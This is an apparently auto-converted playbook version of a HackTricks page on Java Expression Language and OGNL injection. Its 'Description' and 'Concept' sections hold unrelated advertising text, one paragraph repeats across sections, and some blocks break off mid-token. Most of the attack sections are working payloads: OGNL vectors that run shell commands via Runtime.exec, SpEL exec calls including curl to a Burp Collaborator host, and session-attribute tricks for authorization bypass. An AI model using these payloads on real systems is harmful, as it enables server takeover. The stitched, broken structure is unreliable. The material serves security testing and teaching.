# EL - Expression Language

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-812A3521E3CA23B8`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/ssti-server-side-template-injection/el-expression-language.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssti-server-side-template-injection/el-expression-language.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `rfi`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Objective

Reproduce the documented solution for EL - Expression Language and recover the flag.

## Prerequisites

- applicationScope - global application variables requestScope - request variables initParam - application initialization variables sessionScope - session variables param.X - param value where X is the name of a http parameter You will need to cast this variables to String like:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Example
- Basic Example (command 2)
- Basic Example (command 3)
- Detection

## Tools

burpsuite, curl, wget, file

## Phases

### analysis: Basic Example

(You can find another interesting tutorial about EL in https://pentest-tools.com/blog/exploiting-ognl-injection-in-apache-struts/) Download from the Maven repository the jar files: commons-lang3-3.9.jar spring-core-5.2.1.RELEASE.jar commons-logging-1.2.jar spring-expression-5.2.1.RELEASE.jar And create a the following Main.java file: Next compile the code (if you don't have javac installed, install sudo apt install default-jdk): Execute the application with: Note how in the previous example the

```java
import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;

public class Main {
    public static ExpressionParser PARSER;

    public static void main(String[] args) throws Exception {
        PARSER = new SpelExpressionParser();

        System.out.println("Enter a String to evaluate:");
        java.io.BufferedReader stdin = new java.io.BufferedReader(new java.io.InputStreamReader(System.in));
        String input = stdin.readLine();
        Expression exp = PARSER.parseExpression(input);
        String result = exp.getValue().toString();
        System.out.println(result);
    }
}
```

### analysis: Basic Example (command 2)

(You can find another interesting tutorial about EL in https://pentest-tools.com/blog/exploiting-ognl-injection-in-apache-struts/) Download from the Maven repository the jar files: commons-lang3-3.9.jar spring-core-5.2.1.RELEASE.jar commons-logging-1.2.jar spring-expression-5.2.1.RELEASE.jar And create a the following Main.java file: Next compile the code (if you don't have javac installed, install sudo apt install default-jdk): Execute the application with: Note how in the previous example the

```java
javac -cp commons-lang3-3.9.jar:spring-core-5.2.1.RELEASE.jar:spring-expression-5.2.1.RELEASE.jar:commons-lang3-3.9.jar:commons-logging-1.2.jar:. Main.java
```

### analysis: Basic Example (command 3)

(You can find another interesting tutorial about EL in https://pentest-tools.com/blog/exploiting-ognl-injection-in-apache-struts/) Download from the Maven repository the jar files: commons-lang3-3.9.jar spring-core-5.2.1.RELEASE.jar commons-logging-1.2.jar spring-expression-5.2.1.RELEASE.jar And create a the following Main.java file: Next compile the code (if you don't have javac installed, install sudo apt install default-jdk): Execute the application with: Note how in the previous example the

```java
java -cp commons-lang3-3.9.jar:spring-core-5.2.1.RELEASE.jar:spring-expression-5.2.1.RELEASE.jar:commons-lang3-3.9.jar:commons-logging-1.2.jar:. Main
Enter a String to evaluate:
{5*5}
[25]
```

### analysis: Detection

Burp detection J2EE detection Sleep 10 secs

```bash
gk6q${"zkz".toString().replace("k", "x")}doap2
#The value returned was "igk6qzxzdoap2", indicating of the execution of the expression.
```

### analysis: Detection (command 2)

Burp detection J2EE detection Sleep 10 secs

```bash
#J2EEScan Detection vector (substitute the content of the response body with the content of the "INJPARAM" parameter concatenated with a sum of integer):
https://www.example.url/?vulnerableParameter=PRE-${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23parameters.INJPARAM[0])%2c%23kzxs.print(new%20java.lang.Integer(829%2b9))%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}-POST&INJPARAM=HOOK_VAL
```

### analysis: Detection (command 3)

Burp detection J2EE detection Sleep 10 secs

```bash
#Blind detection vector (sleep during 10 seconds)
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40java.lang.Thread%40sleep(10000)%2c1%3f%23xx%3a%23request.toString}
```

### exploitation: RCE

Basic RCE explanation RCE linux RCE Windows (not tested) More RCE

```bash
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23wwww=@java.lang.Runtime@getRuntime(),%23ssss=new%20java.lang.String[3],%23ssss[0]="%2fbin%2fsh",%23ssss[1]="%2dc",%23ssss[2]=%23parameters.INJPARAM[0],%23wwww.exec(%23ssss),%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23parameters.INJPARAM[0])%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}&INJPARAM=touch%20/tmp/InjectedFile.txt
```

**Expected:** #Check the method getRuntime is there
{"".getClass().forName("java.lang.Runtime").getMethods()[6].toString()}
[public static java.lang.Runtime java.lang.Runtime.getRuntime()]

#Execute command (you won't see the command output in the console)
{"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")}
[Process[pid=10892, exitValue=0]]

#Execute command bypassing "getClass"
#{""["class"].forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl .burpcollaborator.net")}

# With HTMl entities injection inside the template

...
// Common RCE payloads
''.class.forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec()
''.class.forName('java.lang.ProcessBuilder').getDeclaredConstructors()[1].newInstance().start()

// Method using Runtime via getDeclaredConstructors
#{session.setAttribute("rtc","".getClass().forName("java.lang.Runtime").getDeclaredConstructors()[0])}
#{session.getAttribute("rtc").setAccessible(true)}
#{sess

### exploitation: RCE (command 2)

Basic RCE explanation RCE linux RCE Windows (not tested) More RCE

```bash
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23wwww=@java.lang.Runtime@getRuntime(),%23ssss=new%20java.lang.String[3],%23ssss[0]="cmd",%23ssss[1]="%2fC",%23ssss[2]=%23parameters.INJPARAM[0],%23wwww.exec(%23ssss),%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23parameters.INJPARAM[0])%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}&INJPARAM=touch%20/tmp/InjectedFile.txt
```

**Expected:** #Check the method getRuntime is there
{"".getClass().forName("java.lang.Runtime").getMethods()[6].toString()}
[public static java.lang.Runtime java.lang.Runtime.getRuntime()]

#Execute command (you won't see the command output in the console)
{"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")}
[Process[pid=10892, exitValue=0]]

#Execute command bypassing "getClass"
#{""["class"].forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl .burpcollaborator.net")}

# With HTMl entities injection inside the template

...
// Common RCE payloads
''.class.forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec()
''.class.forName('java.lang.ProcessBuilder').getDeclaredConstructors()[1].newInstance().start()

// Method using Runtime via getDeclaredConstructors
#{session.setAttribute("rtc","".getClass().forName("java.lang.Runtime").getDeclaredConstructors()[0])}
#{session.getAttribute("rtc").setAccessible(true)}
#{sess

### analysis: Inspecting the environment

applicationScope - global application variables requestScope - request variables initParam - application initialization variables sessionScope - session variables param.X - param value where X is the name of a http parameter You will need to cast this variables to String like:

```bash
${sessionScope.toString()}
```

### exploitation: Authorization bypass example

The application can also use custom variables like:

```bash
${pageContext.request.getSession().setAttribute("admin", true)}
```

### exploitation: Authorization bypass example (command 2)

The application can also use custom variables like:

```bash
${user}
${password}
${employee.FirstName}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/ssti-server-side-template-injection/el-expression-language.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssti-server-side-template-injection/el-expression-language.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
